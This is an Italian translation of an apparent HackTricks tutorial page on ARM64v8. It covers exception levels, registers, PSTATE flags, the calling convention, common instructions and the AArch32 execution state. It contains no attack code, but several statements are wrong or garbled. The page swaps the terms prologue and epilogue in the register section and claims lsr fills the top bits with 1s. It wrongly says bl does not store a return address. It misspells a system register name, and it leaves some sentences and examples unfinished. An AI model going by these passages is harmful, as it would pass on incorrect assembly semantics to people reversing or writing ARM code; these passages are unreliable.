# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>Introduzione ad ARM64v8

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**Livelli di eccezione - EL (ARM64v8)**

Nell’architettura Armv8, i livelli di eccezione (EL) definiscono i privilegi e l’ambiente di esecuzione. L’architettura definisce quattro livelli, da EL0 a EL3, anche se un sistema specifico non deve necessariamente usare ogni livello nel modo descritto da un esempio generico. <sup>[[5]](#references)</sup>

1. **EL0 - Modalità utente**:
   - È il livello con i privilegi più limitati e viene usato per eseguire il normale codice delle applicazioni.
   - Le applicazioni eseguite a EL0 sono isolate le une dalle altre e dal software di sistema, il che aumenta la sicurezza e la stabilità.
2. **EL1 - Modalità kernel del sistema operativo**:
   - La maggior parte dei kernel dei sistemi operativi viene eseguita a questo livello.
   - EL1 dispone di privilegi superiori a EL0 e può accedere alle risorse di sistema, ma con alcune limitazioni volte a garantire l’integrità del sistema. Si passa da EL0 a EL1 con l’istruzione SVC.
3. **EL2 - Modalità hypervisor**:
   - Questo livello viene usato per la virtualizzazione. Un hypervisor in esecuzione a EL2 può gestire più sistemi operativi (ognuno al proprio EL1) sullo stesso hardware fisico.
   - EL2 offre funzionalità per isolare e controllare gli ambienti virtualizzati.
   - Perciò, le applicazioni per macchine virtuali come Parallels possono usare `hypervisor.framework` per interagire con EL2 ed eseguire macchine virtuali senza dover ricorrere a estensioni del kernel.
   - Per passare da EL1 a EL2 si usa l’istruzione `HVC`.
4. **EL3 - Modalità Secure Monitor**:
   - Questo è il livello con i privilegi più elevati e viene spesso usato per l’avvio sicuro e gli ambienti di esecuzione attendibili.
   - EL3 può gestire e controllare gli accessi tra gli stati sicuro e non sicuro (ad esempio, avvio sicuro, sistema operativo attendibile e così via).
   - Quando questa interfaccia è implementata, il software richiede il passaggio al secure monitor tramite l’istruzione `SMC` (Secure Monitor Call).
   - La documentazione meno recente sulla sicurezza Apple trattava spesso la **Kernel Patch Protection (KPP)** insieme ai meccanismi di applicazione delle protezioni a livello di monitor privilegiato. Si tratta di un utile contesto storico, ma le affermazioni assolute secondo cui Apple non usa più EL3 o tutte le piattaforme Apple implementano KPP a EL3 non sono valide per tutte le generazioni. La documentazione Apple attuale descrive invece protezioni come Kernel Integrity Protection, System Coprocessor Integrity Protection, SPTM e TXM; verifica il SoC e la versione del sistema operativo oggetto dell’analisi. <sup>[[6]](#references)</sup>

L’uso di questi livelli consente di gestire in modo strutturato e sicuro i diversi aspetti del sistema, dalle applicazioni utente al software di sistema con i privilegi più elevati. L’approccio di ARMv8 ai livelli di privilegio consente di isolare efficacemente i diversi componenti del sistema, migliorandone così la sicurezza e la robustezza.

## <span class="translation-source-anchor" id="registers-arm64v8"></span>**Registri (ARM64v8)**

ARM64 ha **31 registri per uso generale**, etichettati da `x0` a `x30`. Ognuno può contenere un valore a **64 bit** (8 byte). Per le operazioni a 32 bit, gli stessi registri sono indirizzati come `w0` fino a `w30`. <sup>[[5]](#references)</sup>

1. **`x0`**–**`x7`** : in genere vengono usati come registri temporanei e per passare parametri alle subroutine.
   - **`x0`** contiene anche il valore restituito da una funzione
2. **`x8`** : nel kernel Linux, `x8` viene usato come numero di chiamata di sistema per l'istruzione `svc`. **In macOS si usa x16!**
3. **`x9`**–**`x15`** : altri registri temporanei, spesso utilizzati per le variabili locali.
4. **`x16`** e **`x17`** : **registri di chiamata intra-procedurali**. Registri temporanei per i valori immediati. Vengono usati anche per le chiamate indirette alle funzioni e per gli stub PLT (Procedure Linkage Table).
   - **`x16`** viene usato come **numero di chiamata di sistema** per l'istruzione **`svc`** in **macOS**.
5. **`x18`** : **registro di piattaforma**. Può essere utilizzato come registro per uso generale, ma in alcune piattaforme è riservato a usi specifici della piattaforma: puntatore al blocco dell'ambiente del thread corrente in Windows oppure puntatore alla **struttura dell'attività in esecuzione nel kernel Linux**.
6. **`x19`**–**`x28`** : sono registri preservati dal chiamato. Una funzione deve preservarne i valori per il chiamante, quindi vengono salvati nello stack e ripristinati prima di tornare al chiamante.
7. **`x29`** : **puntatore al frame** , che tiene traccia del frame dello stack. Quando viene creato un nuovo frame dello stack a seguito di una chiamata a funzione, il registro **`x29`** viene **salvato nello stack** e l'indirizzo del puntatore al frame **nuovo** è (l'indirizzo di **`sp`** ) **memorizzato in questo registro**.
   - Questo registro può essere usato anche come **registro per uso generale** , anche se di solito viene usato come riferimento alle **variabili locali**.
8. **`x30`** o **`lr`**: **registro di collegamento** . Contiene l'**indirizzo di ritorno** quando viene eseguita un'istruzione `BL` (Branch with Link) o `BLR` (Branch with Link to Register), salvando il valore di **`pc`** in questo registro.
   - Può anche essere usato come qualsiasi altro registro.
   - Se la funzione corrente deve chiamarne una nuova e quindi sovrascrivere `lr`, lo salva nello stack all'inizio: questa è l'epilogo (`stp x29, x30 , [sp, #-48]; mov x29, sp` -> Salva `fp` e `lr`, riserva spazio e imposta il nuovo `fp`) e lo ripristina alla fine: questo è il prologo (`ldp x29, x30, [sp], #48; ret` -> Ripristina `fp` e `lr` e ritorna).
9. **`sp`** : **puntatore allo stack**, usato per tenere traccia della cima dello stack.
   - Il valore di **`sp`** deve sempre mantenere almeno un **allineamento** a **quadword** , altrimenti può verificarsi un'eccezione di allineamento.
10. **`pc`** : **contatore di programma**, che punta all'istruzione successiva. Questo registro può essere aggiornato solo tramite generazione di eccezioni, ritorni da eccezioni e diramazioni. Le uniche istruzioni ordinarie che possono leggere questo registro sono le istruzioni di diramazione con collegamento (BL, BLR), che salvano l'indirizzo di **`pc`** in **`lr`** (registro di collegamento).
11. **`xzr`** - **Registro zero**. Chiamato anche **`wzr`** nella sua forma a **32** bit. Può essere usato per ottenere facilmente il valore zero (operazione comune) o per eseguire confronti usando **`subs`** , ad esempio **`subs XZR, Xn, #10`** , senza salvare da nessuna parte il risultato (in **`xzr`**).

I registri **`Wn`** sono la versione a **32 bit** del registro **`Xn`** .

> [!TIP]
> I registri da X0 a X18 sono volatili, il che significa che i loro valori possono essere modificati dalle chiamate di funzione e dagli interrupt. I registri da X19 a X28, invece, sono non volatili: i loro valori devono essere preservati durante le chiamate di funzione («salvati dal chiamato»).

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>Registri SIMD e in virgola mobile

Inoltre, ci sono altri **32 registri da 128 bit** che possono essere usati nelle operazioni SIMD (single instruction multiple data) ottimizzate e per eseguire calcoli in virgola mobile. Sono chiamati registri Vn, anche se possono operare anche a **64** bit, a **32** bit, a **16** bit e a **8** bit; in questi casi sono chiamati **`Qn`**, **`Dn`**, **`Sn`**, **`Hn`** e **`Bn`**.

### <span class="translation-source-anchor" id="system-registers"></span>Registri di sistema

**Esistono centinaia di registri di sistema**, chiamati anche registri per scopi speciali (SPR), usati per **monitorare** e **controllare** il comportamento dei **processori** .\
Possono essere letti o impostati solo usando le apposite istruzioni speciali **`mrs`** e **`msr`**.

I registri speciali **`TPIDR_EL0`** e **`TPIDDR_EL0`** si incontrano spesso nel reverse engineering. Il suffisso `EL0` indica il **livello minimo di eccezione** da cui è possibile accedere al registro (in questo caso, EL0 è il normale livello di eccezione (privilegio) usato dai programmi ordinari).\
Sono spesso usati per memorizzare l'**indirizzo di base dell'archiviazione locale al thread** , una regione di memoria. Di solito, il primo è leggibile e scrivibile dai programmi in esecuzione a EL0, mentre il secondo può essere letto da EL0 e scritto da EL1 (ad esempio, dal kernel).

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE** contiene i campi dello stato del processore. In caso di eccezione, lo stato pertinente viene salvato in **`SPSR_ELx`**, dove `x` identifica il livello di eccezione che gestisce l'eccezione, così da poter ripristinare lo stato al ritorno.\
Questi sono i campi accessibili:

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- I flag di condizione **`N`**, **`Z`**, **`C`** e **`V`** :
  - **`N`** indica che l'operazione ha prodotto un risultato negativo
  - **`Z`** indica che l'operazione ha prodotto zero
  - **`C`** indica che si è verificato un riporto nell'operazione
  - **`V`** indica che l'operazione ha prodotto un overflow con segno:
    - La somma di due numeri positivi produce un risultato negativo.
    - La somma di due numeri negativi produce un risultato positivo.
    - Nella sottrazione, quando da un numero positivo più piccolo si sottrae un numero negativo più grande (o viceversa) e il risultato non può essere rappresentato nell’intervallo consentito dalla dimensione in bit specificata.
    - Ovviamente il processore non sa se l’operazione è con segno o senza segno, quindi controlla i flag C e V nelle operazioni e indica se si è verificato un riporto nel caso di un’operazione con segno o senza segno.

> [!WARNING]
> Non tutte le istruzioni aggiornano questi flag. Alcune, come **`CMP`** o **`TST`** , lo fanno, mentre lo fanno anche altre istruzioni con un suffisso s, come **`ADDS`** .

- Il flag **della larghezza corrente dei registri (`nRW`)**: se il flag ha valore 0, al ripristino il programma verrà eseguito nello stato di esecuzione AArch64.
- Il **livello di eccezione** corrente (**`EL`**): un normale programma in esecuzione a EL0 avrà valore 0.
- Il flag **single stepping** (**`SS`**): viene usato dai debugger per eseguire un’istruzione alla volta impostando a 1 il flag SS all’interno di **`SPSR_ELx`** tramite un’eccezione. Il programma eseguirà un’istruzione e genererà un’eccezione di single step.
- Il flag di **stato di eccezione illegale** (**`IL`**): viene usato per indicare che un software privilegiato ha eseguito un trasferimento non valido del livello di eccezione; il flag viene impostato a 1 e il processore genera un’eccezione di stato illegale.
- I flag **`DAIF`** : consentono a un programma privilegiato di mascherare selettivamente alcune eccezioni esterne.
  - Se **`A`** vale 1, significa che verranno generate **interruzioni asincrone** . **`I`** configura la risposta alle **richieste di interruzione** (IRQ) hardware esterne. F è invece relativo alle **richieste di interruzione rapida** (FIR).
- I flag di **selezione del puntatore dello stack** (**`SPS`**): i programmi privilegiati in esecuzione a EL1 o a un livello superiore possono scegliere se usare il proprio registro del puntatore dello stack oppure quello del modello utente (ad es. tra `SP_EL1` e `EL0`). Questo passaggio avviene scrivendo nel registro speciale **`SPSel`** . Non è possibile farlo da EL0.

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**Convenzione di chiamata (ARM64v8)**

La convenzione di chiamata ARM64 specifica che i **primi otto parametri** di una funzione vengono passati nei registri **`x0` fino a `x7`**. I parametri **aggiuntivi** vengono passati sullo **stack**. Il valore di **ritorno** viene restituito nel registro **`x0`** oppure anche in **`x1`** **se è lungo 128 bit**. I registri da **`x19`** a **`x30`** e il registro **`sp`** devono essere **preservati** durante le chiamate di funzione.

Quando si legge una funzione in assembly, occorre individuare il **prologo e l’epilogo della funzione**. Il **prologo** di solito prevede il **salvataggio del frame pointer (`x29`)**, la **configurazione** di un **nuovo frame pointer** e l’**allocazione dello spazio sullo stack**. L’**epilogo** di solito prevede il **ripristino del frame pointer salvato** e il **ritorno** dalla funzione.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Convenzione di chiamata in Swift

Swift ha una **convenzione di chiamata** propria, descritta in [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64)

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**Istruzioni comuni (ARM64v8)**

Le istruzioni ARM64 hanno generalmente il **formato `opcode dst, src1, src2`**, dove **`opcode`** è l'**operazione** da eseguire (come `add`, `sub`, `mov` ecc.), **`dst`** è il registro di **destinazione** in cui verrà memorizzato il risultato, e **`src1`** e **`src2`** sono i registri di **sorgente** . È possibile usare anche valori immediati al posto dei registri sorgente.

- **`mov`**: **Sposta** un valore da un **registro** a un altro.
  - Esempio: `mov x0, x1` — Sposta il valore da `x1` a `x0`.
- **`ldr`**: **Carica** un valore dalla **memoria** in un **registro**.
  - Esempio: `ldr x0, [x1]` — Carica un valore dalla posizione di memoria puntata da `x1` in `x0`.
  - **Modalità con offset**: viene indicato un offset che modifica il puntatore di origine, ad esempio:
    - `ldr x2, [x1, #8]`, caricherà in x2 il valore da x1 + 8
    - `ldr x2, [x0, x1, lsl #2]`, caricherà in x2 un elemento dall'array x0, dalla posizione x1 (indice) \* 4
  - **Modalità pre-indicizzata**: applica i calcoli all'indirizzo di origine, ottiene il risultato e memorizza anche il nuovo indirizzo di origine in quello stesso registro.
    - `ldr x2, [x1, #8]!`, caricherà `x1 + 8` in `x2` e memorizzerà in x1 il risultato di `x1 + 8`
    - `str lr, [sp, #-4]!`, Memorizza il registro di collegamento in sp e aggiorna il registro sp
  - **Modalità post-indicizzata**: è simile alla precedente, ma prima si accede all'indirizzo di memoria, poi si calcola e si memorizza l'offset.
    - `ldr x0, [x1], #8`, carica `x1` in `x0` e aggiorna x1 con `x1 + 8`
  - **Indirizzamento relativo al PC**: in questo caso, l'indirizzo da caricare viene calcolato rispetto al registro PC
    - `ldr x1, =_start`, carica in x1 l'indirizzo di inizio del simbolo `_start` rispetto al PC corrente.
- **`str`**: **Memorizza** un valore da un **registro** nella **memoria**.
  - Esempio: `str x0, [x1]` — Memorizza il valore in `x0` nella posizione di memoria puntata da `x1`.
- **`ldp`**: **Carica una coppia di registri**. Questa istruzione **carica due registri** da posizioni di **memoria consecutive** . L'indirizzo di memoria si ottiene in genere aggiungendo un offset al valore contenuto in un altro registro.
  - Esempio: `ldp x0, x1, [x2]` — Carica `x0` e `x1` dalle posizioni di memoria agli indirizzi `x2` e `x2 + 8`, rispettivamente.
- **`stp`**: **Memorizza una coppia di registri**. Questa istruzione **memorizza due registri** in posizioni di **memoria consecutive** . L'indirizzo di memoria si ottiene in genere aggiungendo un offset al valore contenuto in un altro registro.
  - Esempio: `stp x0, x1, [sp]` — Memorizza `x0` e `x1` nelle posizioni di memoria `sp` e `sp + 8`, rispettivamente.
  - `stp x0, x1, [sp, #16]!` — Memorizza `x0` e `x1` nelle posizioni di memoria `sp+16` e `sp + 24`, rispettivamente, e aggiorna `sp` con `sp+16`.
- **`add`**: **Aggiunge** i valori di due registri e memorizza il risultato in un registro.
  - Sintassi: add(s) Xn1, Xn2, Xn3 | #imm, \[shift #N | RRX]
    - Xn1 -> Destinazione
    - Xn2 -> Operando 1
    - Xn3 | #imm -> Operando 2 (registro o valore immediato)
    - \[shift #N | RRX] -> Esegue uno shift o richiama RRX
  - Esempio: `add x0, x1, x2` — Somma i valori contenuti in `x1` e `x2` e memorizza il risultato in `x0`.
  - `add x5, x5, #1, lsl #12` — Equivale a 4096 (1 spostato a sinistra di 12 posizioni) -> 1 0000 0000 0000 0000
  - **`adds`** Esegue un'operazione `add` e aggiorna i flag.
- **`sub`**: **Sottrae** i valori di due registri e memorizza il risultato in un registro.
  - Controlla la **sintassi** di **`add`** .
  - Esempio: `sub x0, x1, x2` — Sottrae il valore contenuto in `x2` da quello contenuto in `x1` e memorizza il risultato in `x0`.
  - **`subs`** È come sub, ma aggiorna i flag.
- **`mul`**: **Moltiplica** i valori di **due registri** e memorizza il risultato in un registro.
  - Esempio: `mul x0, x1, x2` — Moltiplica i valori contenuti in `x1` e `x2` e memorizza il risultato in `x0`.
- **`div`**: **Divide** il valore di un registro per quello di un altro e memorizza il risultato in un registro.
  - Esempio: `div x0, x1, x2` — Divide il valore contenuto in `x1` per quello contenuto in `x2` e memorizza il risultato in `x0`.
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **Shift logico a sinistra**: aggiunge zeri in coda, spostando in avanti gli altri bit (moltiplica per 2 elevato a n).
  - **Shift logico a destra**: aggiunge 1 all'inizio, spostando indietro gli altri bit (divisione per 2 elevato a n senza segno).
  - **Shift aritmetico a destra**: come **`lsr`**, ma se il bit più significativo è 1, invece di aggiungere zeri, **vengono aggiunti degli 1** (divisione per 2 elevato a n con segno).
  - **Rotazione a destra**: come **`lsr`** , ma i bit rimossi da destra vengono aggiunti a sinistra.
  - **Rotazione a destra con estensione**: come **`ror`**, ma usa il flag di riporto come «bit più significativo». Il flag di riporto viene quindi spostato nel bit 31 e il bit rimosso nel flag di riporto.
- **`bfm`**: **Spostamento di bit**, queste operazioni **copiano i bit `0...n`** da un valore e li collocano nelle posizioni **`m..m+n`**. **`#s`** specifica la posizione del **bit più a sinistra** e **`#r`** la **quantità di rotazione a destra**.
  - Spostamento di bit: `BFM Xd, Xn, #r`
  - Spostamento di bit con segno: `SBFM Xd, Xn, #r, #s`
  - Spostamento di bit senza segno: `UBFM Xd, Xn, #r, #s`
- **Estrazione e inserimento di campi di bit:** copia un campo di bit da un registro e lo copia in un altro registro.
  - **`BFI X1, X2, #3, #4`** Inserisce 4 bit da X2 a partire dal bit 3 di X1
  - **`BFXIL X1, X2, #3, #4`** Estrae quattro bit a partire dal bit 3 di X2 e li copia in X1
  - **`SBFIZ X1, X2, #3, #4`** Estende con segno 4 bit da X2 e li inserisce in X1 a partire dalla posizione del bit 3, azzerando i bit a destra
  - **`SBFX X1, X2, #3, #4`** Estrae 4 bit a partire dal bit 3 di X2, li estende con segno e inserisce il risultato in X1
  - **`UBFIZ X1, X2, #3, #4`** Estende con zeri 4 bit da X2 e li inserisce in X1 a partire dalla posizione del bit 3, azzerando i bit a destra
  - **`UBFX X1, X2, #3, #4`** Estrae 4 bit a partire dal bit 3 di X2 e inserisce in X1 il risultato esteso con zeri.
- **Estensione con segno a X:** Estende il segno di un valore (oppure aggiunge solo zeri nella versione senza segno) per poter eseguire operazioni con esso:
  - **`SXTB X1, W2`** Estende il segno di un byte **da W2 a X1** (`W2` è la metà di `X2`) per riempire i 64 bit
  - **`SXTH X1, W2`** Estende il segno di un numero a 16 bit **da W2 a X1** per riempire i 64 bit
  - **`SXTW X1, W2`** Estende il segno di un byte **da W2 a X1** per riempire i 64 bit
  - **`UXTB X1, W2`** Aggiunge zeri (senza segno) a un byte **da W2 a X1** per riempire i 64 bit
- **`extr`:** Estrae bit da una **coppia concatenata di registri** specificata.
  - Esempio: `EXTR W3, W2, W1, #3` In questo modo **concatena W1+W2** e prende **dal bit 3 di W2 fino al bit 3 di W1** , quindi lo memorizza in W3.
- **`cmp`**: **Confronta** due registri e imposta i flag di condizione. È un **alias di `subs`** che imposta il registro di destinazione sul registro zero. Utile per sapere se `m == n`.
  - Supporta la **stessa sintassi di `subs`**
  - Esempio: `cmp x0, x1` — Confronta i valori in `x0` e `x1` e imposta di conseguenza i flag di condizione.
- **`cmn`**: operando di **confronto negativo** . In questo caso è un **alias di `adds`** e supporta la stessa sintassi. Utile da sapere se `m == -n`.
- **`ccmp`**: confronto condizionale; viene eseguito solo se un confronto precedente è risultato vero e imposta specificamente i bit nzcv.
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> se x1 != x2 e x3 < x4, salta a func
    - Questo perché **`ccmp`** viene eseguito solo se il **`cmp` precedente ha dato `NE`**; in caso contrario, i bit `nzcv` vengono impostati a 0 (e la condizione non sarà soddisfatta dal confronto `blt`).
    - Questo può essere usato anche come `ccmn` (lo stesso ma negativo, come `cmp` rispetto a `cmn`).
- **`tst`**: verifica se almeno una coppia di valori del confronto è composta da due 1 (funziona come un ANDS, senza memorizzare il risultato). È utile per controllare un registro rispetto a un valore e verificare se uno dei bit del registro indicati nel valore è 1.
  - Esempio: `tst X1, #7` Verifica se uno degli ultimi 3 bit di X1 è 1
- **`teq`**: operazione XOR che scarta il risultato
- **`b`**: salto incondizionato
  - Esempio: `b myFunction`
  - Nota: questa istruzione non inserisce l'indirizzo di ritorno nel registro di collegamento (quindi non è adatta per chiamate a subroutine che devono restituire il controllo).
- **`bl`**: **salto** con collegamento, usato per **chiamare** una **subroutine**. Memorizza l'**indirizzo di ritorno in `x30`**.
  - Esempio: `bl myFunction` — Chiama la funzione `myFunction` e memorizza l'indirizzo di ritorno in `x30`.
  - Nota: questa istruzione non inserisce l'indirizzo di ritorno nel registro di collegamento (quindi non è adatta per chiamate a subroutine che devono restituire il controllo).
- **`blr`**: **salto** con collegamento al registro, usato per **chiamare** una **subroutine** il cui obiettivo è **specificato** in un **registro**. Memorizza l'indirizzo di ritorno in `x30`. (Questo è
  - Esempio: `blr x1` — Chiama la funzione il cui indirizzo è contenuto in `x1` e memorizza l'indirizzo di ritorno in `x30`.
- **`ret`**: **ritorno** dalla **subroutine**, in genere usando l'indirizzo in **`x30`**.
  - Esempio: `ret` — Ritorna dalla subroutine corrente usando l'indirizzo di ritorno in `x30`.
- **`b.<cond>`**: salti condizionali
  - **`b.eq`**: **salta se uguale**, in base all'istruzione `cmp` precedente.
    - Esempio: `b.eq label` — Se l'istruzione `cmp` precedente ha rilevato che i due valori sono uguali, salta a `label`.
  - **`b.ne`**: **salta se diverso**. Questa istruzione controlla i flag di condizione (impostati da un'istruzione di confronto precedente) e, se i valori confrontati sono diversi, salta a un'etichetta o a un indirizzo.
    - Esempio: dopo l'istruzione `cmp x0, x1`, `b.ne label` — Se i valori in `x0` e `x1` sono diversi, salta a `label`.
- **`cbz`**: **confronta e salta se zero (Compare and Branch on Zero)**. Questa istruzione confronta un registro con zero e, se sono uguali, salta a un'etichetta o a un indirizzo.
  - Esempio: `cbz x0, label` — Se il valore in `x0` è zero, salta a `label`.
- **`cbnz`**: **confronta e salta se diverso da zero (Compare and Branch on Non-Zero)**. Questa istruzione confronta un registro con zero e, se sono diversi, salta a un'etichetta o a un indirizzo.
  - Esempio: `cbnz x0, label` — Se il valore in `x0` è diverso da zero, salta a `label`.
- **`tbnz`**: verifica il bit e salta se è diverso da zero
  - Esempio: `tbnz x0, #8, label`
- **`tbz`**: verifica il bit e salta se è zero
  - Esempio: `tbz x0, #8, label`
- **Operazioni di selezione condizionale**: sono operazioni il cui comportamento varia in base ai bit di condizione.
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> Se vero, X0 = X1; se falso, X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> Se vero, Xd = Xn; se falso, Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> Se vero, Xd = Xn + 1; se falso, Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> Se vero, Xd = Xn; se falso, Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> Se vero, Xd = NOT(Xn); se falso, Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> Se vero, Xd = Xn; se falso, Xd = - Xm
  - `cneg Xd, Xn, cond` -> Se vero, Xd = - Xn; se falso, Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> Se vero, Xd = 1; se falso, Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> Se vero, Xd = \<tutti 1>, se falso, Xd = 0
- **`adrp`**: calcola l'**indirizzo di pagina di un simbolo** e lo memorizza in un registro.
  - Esempio: `adrp x0, symbol` — Calcola l'indirizzo di pagina di `symbol` e lo memorizza in `x0`.
- **`ldrsw`**: **carica** dalla memoria un valore con segno a **32 bit** ed **estende il segno a 64** bit. Si usa nei casi SWITCH più comuni.
  - Esempio: `ldrsw x0, [x1]` — Carica dalla posizione di memoria indicata da `x1` un valore con segno a 32 bit, ne estende il segno a 64 bit e lo memorizza in `x0`.
- **`stur`**: **memorizza il valore di un registro in una posizione di memoria**, usando un offset rispetto a un altro registro.
  - Esempio: `stur x0, [x1, #4]` — Memorizza il valore in `x0` all'indirizzo di memoria che si trova 4 byte dopo l'indirizzo attualmente contenuto in `x1`.
- **`svc`** : Esegue una **chiamata di sistema**. È l’abbreviazione di «Supervisor Call». Quando il processore esegue questa istruzione, **passa dalla modalità utente alla modalità kernel** e salta a una posizione specifica in memoria in cui si trova il codice di **gestione delle chiamate di sistema del kernel** .

  - Example:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**Prologo della funzione**

1. **Salva il registro di collegamento e il puntatore al frame nello stack**:

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

2. **Imposta il nuovo puntatore al frame**: `mov x29, sp` (imposta il nuovo puntatore al frame per la funzione corrente)
3. **Alloca spazio nello stack per le variabili locali** (se necessario): `sub sp, sp, <size>` (dove `<size>` è il numero di byte necessari)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Epilogo della funzione**

1. **Dealloca le variabili locali (se ne sono state allocate)**: `add sp, sp, <size>`
2. **Ripristina il registro di collegamento e il puntatore al frame**:

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **Ritorna**: `ret` (restituisce il controllo al chiamante usando l'indirizzo nel registro di collegamento)

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>Protezioni comuni della memoria ARM

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>Stato di esecuzione AARCH32

Armv8-A supporta l'esecuzione di programmi a 32 bit. **AArch32** può funzionare con uno dei **due set di istruzioni**: **`A32`** e **`T32`** e può passare dall'uno all'altro tramite **`interworking`**.\
I programmi a 64 bit **privilegiati** possono pianificare l'**esecuzione di programmi a 32 bit** eseguendo un trasferimento del livello di eccezione a un livello inferiore a 32 bit.\
Si noti che il passaggio da 64 bit a 32 bit avviene abbassando il livello di eccezione (ad esempio, un programma a 64 bit in EL1 che avvia un programma in EL0). Questo avviene impostando **il bit 4 di** **`SPSR_ELx`** , il registro speciale, **a 1** quando il thread del processo `AArch32` è pronto per essere eseguito; il resto di `SPSR_ELx` memorizza il CPSR dei programmi **`AArch32`** . Quindi, il processo privilegiato esegue l'istruzione **`ERET`** e il processore passa ad **`AArch32`** , entrando in A32 o T32 a seconda del CPSR.

L'**`interworking`** avviene usando i bit J e T del CPSR. `J=0` e `T=0` significa **`A32`** , mentre `J=0` e `T=1` significa **T32**. In pratica, questo si traduce nell'impostare **il bit meno significativo a 1** per indicare che il set di istruzioni è T32.\
Questo viene impostato durante le **istruzioni di salto interworking,** ma può anche essere impostato direttamente con altre istruzioni quando il PC è il registro di destinazione. Esempio:

Un altro esempio:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>Registri

Ci sono 16 registri a 32 bit (r0-r15). **Da r0 a r14** possono essere usati per **qualsiasi operazione**, tuttavia alcuni di essi sono solitamente riservati:

- **`r15`**: contatore di programma (sempre). Contiene l’indirizzo dell’istruzione successiva. In A32, current + 8; in T32, current + 4.
- **`r11`**: puntatore al frame
- **`r12`**: registro per le chiamate intraprocedurali
- **`r13`**: puntatore allo stack (si noti che lo stack è sempre allineato a 16 byte)
- **`r14`**: registro di collegamento

Inoltre, i registri vengono salvati nei **`banked registries`**. Si tratta di aree che memorizzano i valori dei registri e consentono di **cambiare rapidamente contesto** nella gestione delle eccezioni e nelle operazioni privilegiate, evitando di dover salvare e ripristinare manualmente i registri ogni volta.\
Questo avviene **salvando lo stato del processore dal `CPSR` allo `SPSR`** della modalità del processore a cui viene gestita l’eccezione. Al ritorno dall’eccezione, il **`CPSR`** viene ripristinato dallo **`SPSR`**.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - Registro di stato del programma corrente

In AArch32, il CPSR funziona in modo simile a **`PSTATE`** in AArch64 ed è memorizzato anche in **`SPSR_ELx`** quando si verifica un’eccezione, per ripristinare successivamente l’esecuzione:

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

I campi sono suddivisi in alcuni gruppi:

- Application Program Status Register (APSR): flag aritmetici, accessibili da EL0
- Registri dello stato di esecuzione: comportamento del processo (gestito dal sistema operativo).

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>Registro di stato del programma applicativo (APSR)

- I flag **`N`**, **`Z`**, **`C`**, **`V`** (proprio come in AArch64)
- Il flag **`Q`** : viene impostato a 1 ogni volta che durante l’esecuzione di un’istruzione aritmetica saturante specializzata si verifica una **saturazione intera** . Una volta impostato su **`1`**, mantiene il valore finché non viene impostato manualmente su 0. Inoltre, non esistono istruzioni che ne controllino implicitamente il valore: è necessario leggerlo manualmente.
- Flag **`GE`** (maggiore o uguale): vengono usati nelle operazioni SIMD (Single Instruction, Multiple Data), come «somma parallela» e «sottrazione parallela». Queste operazioni consentono di elaborare più dati con una singola istruzione.

  Ad esempio, l’istruzione **`UADD8`** **somma in parallelo quattro coppie di byte** (provenienti da due operandi a 32 bit) e memorizza i risultati in un registro a 32 bit. Quindi **imposta i flag `GE` nell’`APSR`** in base a questi risultati. Ogni flag GE corrisponde a una delle somme di byte e indica se la somma per quella coppia di byte **è andata in overflow**.

  L’istruzione **`SEL`** usa questi flag GE per eseguire azioni condizionali.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>Registri dello stato di esecuzione

- I bit **`J`** e **`T`** : **`J`** dovrebbe essere 0 e, se **`T`** è 0, viene utilizzato il set di istruzioni A32, mentre se è 1, viene utilizzato il set T32.
- **Registro dello stato del blocco IT** (`ITSTATE`): sono i bit da 10 a 15 e 25-26. Memorizzano le condizioni per le istruzioni all’interno di un gruppo preceduto da **`IT`** .
- Bit **`E`** : indica l’**endianness**.
- **Bit della modalità e della maschera delle eccezioni** (0-4): determinano lo stato di esecuzione corrente. Il **quinto** indica se il programma viene eseguito a 32 bit (valore 1) o a 64 bit (valore 0). Gli altri 4 rappresentano la **modalità dell’eccezione attualmente in uso** (quando si verifica un’eccezione e viene gestita). Il valore impostato **indica la priorità corrente** nel caso in cui venga generata un’altra eccezione durante la gestione di questa.

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

